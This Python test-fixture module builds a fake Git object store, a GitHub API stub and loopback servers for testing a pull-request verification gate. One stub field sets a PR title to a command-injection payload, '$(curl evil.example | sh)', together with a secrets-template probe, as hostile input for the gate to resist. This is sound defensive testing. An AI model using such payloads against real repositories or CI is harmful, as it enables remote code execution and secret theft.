"""Offline Git fixtures shared by the v0.3.0b gate and importer tests (not a test module).

- ``FakeRepo``     an in-memory Git object store (blobs, trees, commits) whose OIDs are the
                   real Git SHA-1 object ids, computed here independently of the gate;
- ``StubGitHub``   a stub of the GitHub Git Database API over a ``FakeRepo``, implementing
                   ``GitObjectTransport`` and recording every request;
- ``Scenario``     a base commit ``B`` on ``main`` plus a fork pull request head ``H``;
- ``git`` / ``init_bare`` / ``commit_files``  real local ``git`` in a temporary directory.

Nothing here opens a socket. All repository content is synthetic.
"""

from __future__ import annotations

import base64
import contextlib
import hashlib
import http.server
import json
import os
import subprocess
import threading
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path

from fermi_desk.errors import GitGateError
from fermi_desk.intake.git_gate import ACCEPT_RAW, GitRequest, verify_pull_request_tree
from v03_helpers import Bundle

OWNER, REPO = "fermidesk", "fermi-desk"
REPO_ID = 987654321
FORK_REPO_ID = 555000111
PR_NUMBER = 7
REPO_PATH = f"/repos/{OWNER}/{REPO}"


# ------------------------------------------------------------ in-memory object store
@dataclass(frozen=True)
class Node:
    """A tree entry that is not a plain ``100644`` file.

    ``Node("100755", b"...")`` an executable, ``Node("120000", b"target")`` a symlink,
    ``Node("160000", oid=...)`` a gitlink, ``Node("040000")`` an empty directory.
    """

    mode: str
    data: bytes = b""
    oid: str | None = None


EMPTY_DIR = Node("040000")


def _hash(kind: bytes, body: bytes) -> str:
    return hashlib.sha1(kind + b" " + str(len(body)).encode() + b"\x00" + body).hexdigest()


class FakeRepo:
    """Blobs, trees and commits addressed by their real Git SHA-1 object ids."""

    def __init__(self) -> None:
        self.blobs: dict[str, bytes] = {}
        self.trees: dict[str, list[tuple[str, str, str]]] = {}  # oid -> [(name, mode, oid)]
        self.commits: dict[str, str] = {}  # commit sha -> root tree oid

    def blob(self, data: bytes) -> str:
        oid = _hash(b"blob", data)
        self.blobs[oid] = data
        return oid

    def tree(self, entries: list[tuple[str, str, str]]) -> str:
        """``entries`` are ``(name, mode, oid)``; sorted and hashed by Git's tree rules."""

        def key(entry):
            name = entry[0].encode("utf-8")
            return name + b"/" if entry[1] == "040000" else name

        body = b"".join(
            mode.lstrip("0").encode() + b" " + name.encode("utf-8") + b"\x00" + bytes.fromhex(oid)
            for name, mode, oid in sorted(entries, key=key)
        )
        oid = _hash(b"tree", body)
        self.trees[oid] = sorted(entries, key=key)
        return oid

    def tree_from_files(self, files: dict[str, bytes | Node]) -> str:
        """Build nested trees from ``{path: bytes | Node}`` and return the root tree oid."""
        here: list[tuple[str, str, str]] = []
        nested: dict[str, dict[str, bytes | Node]] = {}
        for path, value in files.items():
            name, _, rest = path.partition("/")
            if rest:
                nested.setdefault(name, {})[rest] = value
            elif isinstance(value, Node):
                if value.mode == "040000":
                    here.append((name, "040000", self.tree([])))
                else:
                    oid = value.oid if value.oid is not None else self.blob(value.data)
                    here.append((name, value.mode, oid))
            else:
                here.append((name, "100644", self.blob(value)))
        for name, children in nested.items():
            here.append((name, "040000", self.tree_from_files(children)))
        return self.tree(here)

    def commit(self, tree_oid: str, parents: tuple[str, ...] = (), note: str = "") -> str:
        body = f"tree {tree_oid}\n" + "".join(f"parent {p}\n" for p in parents) + f"\n{note}\n"
        sha = _hash(b"commit", body.encode())
        self.commits[sha] = tree_oid
        return sha

    def type_of(self, mode: str) -> str:
        return "tree" if mode == "040000" else "commit" if mode == "160000" else "blob"

    def listing(self, oid: str, *, recursive: bool, prefix: str = "") -> list[dict]:
        rows = []
        for name, mode, child in self.trees[oid]:
            kind = self.type_of(mode)
            row = {"path": prefix + name, "mode": mode, "type": kind, "sha": child}
            if kind == "blob":
                row["size"] = len(self.blobs[child])
            rows.append(row)
            if recursive and kind == "tree":
                rows.extend(self.listing(child, recursive=True, prefix=f"{prefix}{name}/"))
        return rows


# -------------------------------------------------------------- GitHub API stub
class StubGitHub:
    """A ``GitObjectTransport`` over a ``FakeRepo``. Records every request it serves.

    Like GitHub, it treats *any* ``recursive`` query parameter as true, whatever its value.
    """

    def __init__(self, repo: FakeRepo, *, base_sha: str, head_sha: str) -> None:
        self.repo = repo
        self.requests: list[GitRequest] = []
        self.main_sha = base_sha
        self.pull = {
            "number": PR_NUMBER,
            "state": "open",
            "title": "$(curl evil.example | sh) `id` ${{ secrets.TOKEN }}",
            "base": {
                "ref": "main",
                "sha": base_sha,
                "repo": {"id": REPO_ID, "full_name": f"{OWNER}/{REPO}"},
            },
            "head": {
                "ref": "data/rec-0001",
                "sha": head_sha,
                "repo": {"id": FORK_REPO_ID, "full_name": f"contributor/{REPO}"},
            },
        }
        self.truncate_recursive: set[str] | bool = set()  # tree oids (True: every tree)
        self.lie_about_truncation = False  # serve a partial listing flagged complete
        self.blob_overrides: dict[str, bytes] = {}
        self.tree_overrides: dict[str, dict] = {}
        self.pad_tree_responses = 0  # extra bytes of whitespace on every tree response

    # ---------------------------------------------------------------- queries
    def paths(self) -> list[str]:
        return [request.path for request in self.requests]

    def tree_requests(self) -> list[GitRequest]:
        return [r for r in self.requests if r.path.startswith(f"{REPO_PATH}/git/trees/")]

    def blob_requests(self) -> list[GitRequest]:
        return [r for r in self.requests if r.path.startswith(f"{REPO_PATH}/git/blobs/")]

    # ----------------------------------------------------------------- routing
    def fetch(self, request: GitRequest, *, max_bytes: int) -> bytes:
        self.requests.append(request)
        body = self._route(request)
        if len(body) > max_bytes:
            raise GitGateError("response_too_large", f"{request.path}: {len(body)} > {max_bytes}")
        return body

    def _route(self, request: GitRequest) -> bytes:
        assert request.path.startswith(REPO_PATH + "/"), request.path
        tail = request.path[len(REPO_PATH) :]
        if tail == f"/pulls/{PR_NUMBER}":
            return json.dumps(self.pull).encode()
        if tail == "/git/ref/heads/main":
            ref = {"ref": "refs/heads/main", "object": {"type": "commit", "sha": self.main_sha}}
            return json.dumps(ref).encode()
        if tail.startswith("/git/commits/"):
            sha = tail.rsplit("/", 1)[1]
            return json.dumps({"sha": sha, "tree": {"sha": self.repo.commits[sha]}}).encode()
        if tail.startswith("/git/trees/"):
            return self._tree(tail.rsplit("/", 1)[1], request)
        if tail.startswith("/git/blobs/"):
            oid = tail.rsplit("/", 1)[1]
            data = self.blob_overrides.get(oid, self.repo.blobs[oid])
            if request.accept == ACCEPT_RAW:
                return data
            doc = {"sha": oid, "encoding": "base64", "content": base64.encodebytes(data).decode()}
            return json.dumps(doc).encode()
        raise AssertionError(f"the gate requested an endpoint it must never use: {request.path}")

    def _tree(self, oid: str, request: GitRequest) -> bytes:
        if oid in self.tree_overrides:
            return json.dumps(self.tree_overrides[oid]).encode()
        recursive = any(key == "recursive" for key, _ in request.query)
        rows = self.repo.listing(oid, recursive=recursive)
        truncated = False
        if recursive and (self.truncate_recursive is True or oid in self.truncate_recursive):
            rows = rows[: max(1, len(rows) // 2)]
            truncated = not self.lie_about_truncation
        doc = {"sha": oid, "tree": rows, "truncated": truncated}
        return json.dumps(doc).encode() + b" " * self.pad_tree_responses


# --------------------------------------------------------------------- scenario
SPEC_NAME, ASSIGNMENT_NAME = "spec.json", "assignment.json"


@dataclass
class Scenario:
    """``main`` at commit ``B`` and a fork pull request whose head is ``H``.

    ``registered`` is the envelope the maintainers froze: its spec (and Tier-1 assignment)
    are committed on ``B`` under ``data/missions/<job_id>/``. ``bundle`` is what the fork
    submits; by default it is the same envelope. ``head_extra`` / ``head_remove`` edit the
    fork's tree relative to ``B`` plus the bundle.
    """

    tier: str = "0_compute"
    bundle: Bundle | None = None
    registered: Bundle | None = None
    base_extra: dict[str, bytes | Node] = field(default_factory=dict)
    head_extra: dict[str, bytes | Node] = field(default_factory=dict)
    head_remove: tuple[str, ...] = ()
    register_spec: bool = True
    register_assignment: bool = True

    def __post_init__(self) -> None:
        self.repo = FakeRepo()
        if self.registered is None:
            self.registered = Bundle(self.tier).build()
        if self.bundle is None:
            self.bundle = Bundle(self.tier).build()
        self.tier = self.bundle.tier

    def base_files(self) -> dict[str, bytes | Node]:
        job = self.registered.job_id
        root = self.registered.root
        files: dict[str, bytes | Node] = {
            "README.md": b"# synthetic upstream\n",
            "pyproject.toml": b"[project]\nname = 'synthetic'\n",
            ".github/workflows/ci.yml": b"on: push\n",
            "src/pkg/__init__.py": b"",
            "src/pkg/core.py": b"VALUE = 1\n",
            # main legitimately holds an executable: an unchanged sibling is never judged.
            "scripts/run.sh": Node("100755", b"#!/bin/sh\necho ok\n"),
            # An earlier accepted attempt and its ledger record, already on main.
            f"artifacts/{job}/0/manifest.json": b'{"earlier": true}\n',
            "ledger/rec-0000.json": b'{"earlier": true}\n',
        }
        if self.register_spec:
            files[f"data/missions/{job}/{SPEC_NAME}"] = self.registered.files[
                f"{root}/mission_spec.json"
            ]
        if self.registered.tier == "1_archival" and self.register_assignment:
            files[f"data/missions/{job}/{ASSIGNMENT_NAME}"] = self.registered.files[
                f"{root}/witnessed_assignment.json"
            ]
        files.update(self.base_extra)
        return files

    def head_files(self) -> dict[str, bytes | Node]:
        files = dict(self.base_files())
        files.update(self.bundle.files)
        for path, value in self.head_extra.items():
            # A new path replaces whatever it is incompatible with: a file that sits where
            # it needs a directory, or a directory that sits where it puts a file.
            parts = path.split("/")
            ancestors = {"/".join(parts[:depth]) for depth in range(1, len(parts))}
            for existing in [p for p in files if p in ancestors or p.startswith(path + "/")]:
                del files[existing]
            files[path] = value
        for path in self.head_remove:
            del files[path]
        return files

    def build(self) -> StubGitHub:
        self.base_tree = self.repo.tree_from_files(self.base_files())
        self.head_tree = self.repo.tree_from_files(self.head_files())
        self.base_sha = self.repo.commit(self.base_tree, note="main")
        # The fork branch has its own history: H is not a child of B alone.
        fork_mid = self.repo.commit(self.base_tree, (self.base_sha,), note="fork wip")
        self.head_sha = self.repo.commit(self.head_tree, (fork_mid,), note="fork head")
        self.stub = StubGitHub(self.repo, base_sha=self.base_sha, head_sha=self.head_sha)
        return self.stub

    def verify(self, **overrides):
        if not hasattr(self, "stub"):
            self.build()
        kwargs = {
            "owner": OWNER,
            "repo": REPO,
            "expected_upstream_repo_id": REPO_ID,
            "pr_number": PR_NUMBER,
            "base_commit_sha": self.base_sha,
        }
        kwargs.update(overrides)
        return verify_pull_request_tree(self.stub, **kwargs)


# ------------------------------------------------------------------- real git
def git_env(home: Path) -> dict[str, str]:
    """A minimal environment for the *fixture* git calls: no user or system configuration."""
    env = {k: v for k, v in os.environ.items() if not k.upper().startswith("GIT_")}
    env.update(
        GIT_CONFIG_NOSYSTEM="1",
        GIT_CONFIG_GLOBAL=os.devnull,
        GIT_TERMINAL_PROMPT="0",
        GIT_AUTHOR_NAME="Fixture Author",
        GIT_AUTHOR_EMAIL="author@example.invalid",
        GIT_COMMITTER_NAME="Fixture Committer",
        GIT_COMMITTER_EMAIL="committer@example.invalid",
        GIT_AUTHOR_DATE="2026-11-28T12:00:00+00:00",
        GIT_COMMITTER_DATE="2026-11-28T12:00:00+00:00",
        HOME=str(home),
    )
    return env


def git(cwd: Path, *args: str, stdin: bytes | None = None) -> str:
    """Run real ``git`` in ``cwd`` and return its stripped stdout."""
    done = subprocess.run(
        ["git", "-c", "core.autocrlf=false", "-c", "init.defaultBranch=main", *args],
        cwd=cwd,
        input=stdin,
        capture_output=True,
        env=git_env(cwd),
        check=False,
    )
    if done.returncode != 0:
        raise AssertionError(f"git {' '.join(args)} failed: {done.stderr.decode(errors='replace')}")
    return done.stdout.decode().strip()


def init_bare(path: Path) -> Path:
    path.mkdir(parents=True)
    git(path, "init", "--bare", "--quiet", ".")
    return path


def clone(remote: Path, path: Path) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    git(path.parent, "clone", "--quiet", str(remote), path.name)
    return path


def commit_files(work: Path, files: dict[str, bytes], message: str) -> str:
    """Write ``files`` (raw bytes, no filtering) into a work tree, commit, return the commit id."""
    for rel, raw in files.items():
        target = work.joinpath(*rel.split("/"))
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(raw)
    git(work, "add", "--all")
    git(work, "commit", "--quiet", "--allow-empty", "-m", message)
    return git(work, "rev-parse", "HEAD")


def plumb_commit(
    work: Path, parent: str, files: dict[str, bytes], message: str, *, tree_of: str | None = None
) -> str:
    """Commit a tree plus ``files`` using plumbing only, so bytes are stored exactly.

    The tree starts from ``tree_of`` (default: ``parent``); the commit's parent is
    ``parent``. ``git add`` would apply attribute and line-ending conversion; this never does.
    """
    index = work / ".git" / "fixture-index"
    if index.exists():
        index.unlink()
    env = {"GIT_INDEX_FILE": str(index)}
    _git_env(work, env, "read-tree", tree_of or parent)
    for rel, raw in sorted(files.items()):
        oid = _git_env(work, env, "hash-object", "-w", "--no-filters", "--stdin", stdin=raw)
        _git_env(work, env, "update-index", "--add", "--cacheinfo", f"100644,{oid},{rel}")
    tree = _git_env(work, env, "write-tree")
    return _git_env(work, env, "commit-tree", tree, "-p", parent, "-m", message)


def _git_env(cwd: Path, extra: dict[str, str], *args: str, stdin: bytes | None = None) -> str:
    done = subprocess.run(
        ["git", "-c", "core.autocrlf=false", *args],
        cwd=cwd,
        input=stdin,
        capture_output=True,
        env={**git_env(cwd), **extra},
        check=False,
    )
    if done.returncode != 0:
        raise AssertionError(f"git {' '.join(args)} failed: {done.stderr.decode(errors='replace')}")
    return done.stdout.decode().strip()


def git_ok(cwd: Path, *args: str) -> bool:
    """True when the git command exits 0 (for existence probes such as ``cat-file -e``)."""
    done = subprocess.run(
        ["git", *args], cwd=cwd, capture_output=True, env=git_env(cwd), check=False
    )
    return done.returncode == 0


def git_bytes(cwd: Path, *args: str) -> bytes:
    done = subprocess.run(
        ["git", *args], cwd=cwd, capture_output=True, env=git_env(cwd), check=True
    )
    return done.stdout


class RepoTransport:
    """Serves the Git Database API from a real local repository holding both ``B`` and ``H``.

    Used to run the gate end to end over real Git objects, with no network.
    """

    def __init__(self, repo: Path, *, base_sha: str, head_sha: str) -> None:
        self.repo = repo
        self.main_sha = base_sha
        self.requests: list[GitRequest] = []
        self.pull = {
            "number": PR_NUMBER,
            "state": "open",
            "base": {
                "ref": "main",
                "sha": base_sha,
                "repo": {"id": REPO_ID, "full_name": f"{OWNER}/{REPO}"},
            },
            "head": {"ref": "data", "sha": head_sha, "repo": {"id": FORK_REPO_ID}},
        }

    def fetch(self, request: GitRequest, *, max_bytes: int) -> bytes:
        self.requests.append(request)
        tail = request.path[len(REPO_PATH) :]
        if tail == f"/pulls/{PR_NUMBER}":
            body = json.dumps(self.pull).encode()
        elif tail == "/git/ref/heads/main":
            ref = {"ref": "refs/heads/main", "object": {"type": "commit", "sha": self.main_sha}}
            body = json.dumps(ref).encode()
        elif tail.startswith("/git/commits/"):
            sha = tail.rsplit("/", 1)[1]
            tree = git(self.repo, "rev-parse", f"{sha}^{{tree}}")
            body = json.dumps({"sha": sha, "tree": {"sha": tree}}).encode()
        elif tail.startswith("/git/trees/"):
            oid = tail.rsplit("/", 1)[1]
            recursive = any(key == "recursive" for key, _ in request.query)
            flags = ["-l", "-z", "-r", "-t"] if recursive else ["-l", "-z"]
            rows = []
            for record in git_bytes(self.repo, "ls-tree", *flags, oid).split(b"\x00"):
                if not record:
                    continue
                meta, path = record.split(b"\t", 1)
                mode, kind, sha, size = meta.decode().split()
                row = {"path": path.decode(), "mode": mode, "type": kind, "sha": sha}
                if kind == "blob":
                    row["size"] = int(size)
                rows.append(row)
            body = json.dumps({"sha": oid, "tree": rows, "truncated": False}).encode()
        elif tail.startswith("/git/blobs/"):
            assert request.accept == ACCEPT_RAW
            body = git_bytes(self.repo, "cat-file", "blob", tail.rsplit("/", 1)[1])
        else:
            raise AssertionError(f"unexpected endpoint {request.path}")
        if len(body) > max_bytes:
            raise GitGateError("response_too_large", f"{request.path}: {len(body)} > {max_bytes}")
        return body


# ------------------------------------------------- loopback HTTP front for a transport
class ApiHandler(http.server.BaseHTTPRequestHandler):
    """Serves ``server.backend`` (any ``GitObjectTransport``) over plain loopback HTTP.

    A few fixed paths exercise the HTTP client itself: ``/redirect`` (302), ``/missing``
    (404), ``/stream`` (5,000 bytes with no Content-Length) and ``/declared`` (5,000 bytes
    with one).
    """

    protocol_version = "HTTP/1.0"  # close-delimited bodies: no Content-Length is needed

    def log_message(self, *args):  # keep pytest output clean
        pass

    def _reply(self, status: int, body: bytes = b"", headers: dict | None = None) -> None:
        self.send_response(status)
        for key, value in (headers or {}).items():
            self.send_header(key, value)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        server = self.server
        # Header names are case-insensitive on the wire; keep them lower-cased.
        server.seen.append((self.path, {k.lower(): v for k, v in self.headers.items()}))
        parts = urllib.parse.urlsplit(self.path)
        if parts.path == "/redirect":
            return self._reply(302, headers={"Location": "/target"})
        if parts.path == "/missing":
            return self._reply(404)
        if parts.path == "/stream":
            return self._reply(200, b"x" * 5_000)
        if parts.path == "/declared":
            return self._reply(200, b"x" * 5_000, {"Content-Length": "5000"})
        try:
            request = GitRequest(
                parts.path,
                tuple(urllib.parse.parse_qsl(parts.query, keep_blank_values=True)),
                self.headers.get("Accept", ""),
            )
            body = server.backend.fetch(request, max_bytes=10**9)
        except (AssertionError, KeyError, AttributeError):
            return self._reply(404)
        return self._reply(200, body, {"Content-Length": str(len(body))})


@contextlib.contextmanager
def loopback_api(backend=None):
    """Yield ``(server, base_url)`` for a loopback HTTP server in a background thread."""
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), ApiHandler)
    server.seen = []
    server.backend = backend
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield server, f"http://127.0.0.1:{server.server_address[1]}"
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)
